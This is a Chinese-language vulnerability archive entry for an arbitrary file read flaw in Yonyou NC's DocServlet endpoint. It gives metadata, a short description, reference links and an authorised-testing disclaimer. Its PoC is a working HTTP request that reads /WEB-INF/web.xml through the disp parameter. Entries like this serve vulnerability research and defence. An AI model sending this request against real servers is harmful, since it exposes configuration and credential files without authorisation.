---
title: 用友NC DocServlet 接口存在任意文件读取漏洞
cve: ''
severity: 中危
type: 文件读取
vendor: 用友
product: 用友NC
published: '2023-11-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ccb7f58c-ef27-49c0-a179-5e0ed9137000
biupoc_url: https://poc.biu.life/ti/Sn6tiHON9UKBhpsUHuhHjM_p4FKIsJR7uXBDK4NRwxBbt6vJYBT8oJM0lIDFIuuBHlHmYGEYNX5NwrdnD5x5BvFBQwONhlGMLkxhzcKqiGpcRLs
references:
- https://www.ihonker.com/thread-33379-1-1.html
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-nc-DocServlet-fileread.html
- https://security.zone.ci/vulns/msec/307878.html
- https://www.ddpoc.com/DVB-2023-5445.html
- https://cn-sec.com/archives/2511279.html
---

# 用友NC DocServlet 接口存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sn6tiHON9UKBhpsUHuhHjM_p4FKIsJR7uXBDK4NRwxBbt6vJYBT8oJM0lIDFIuuBHlHmYGEYNX5NwrdnD5x5BvFBQwONhlGMLkxhzcKqiGpcRLs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：用友NC
- **收录日期**：2023-11-21
- **PoC 状态**：Public

## 描述

NC Cloud是一款大型企业数字化平台， 聚焦数字化管理、数字化经营、数字化商业，帮助大型企业实现 人、财、物、客的全面数字化，其nc.uap.lfw.file.action.DocServlet 存在任意文件读取漏洞

## PoC

```http
GET /servlet/~webrt/nc.uap.lfw.file.action.DocServlet?disp=/WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2023/2023_用友nc-docservlet-接口存在任意文件读取漏洞.http`](../../pocs/2023/2023_用友nc-docservlet-接口存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ccb7f58c-ef27-49c0-a179-5e0ed9137000
- https://www.ihonker.com/thread-33379-1-1.html
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-nc-DocServlet-fileread.html
- https://security.zone.ci/vulns/msec/307878.html
- https://www.ddpoc.com/DVB-2023-5445.html
- https://cn-sec.com/archives/2511279.html
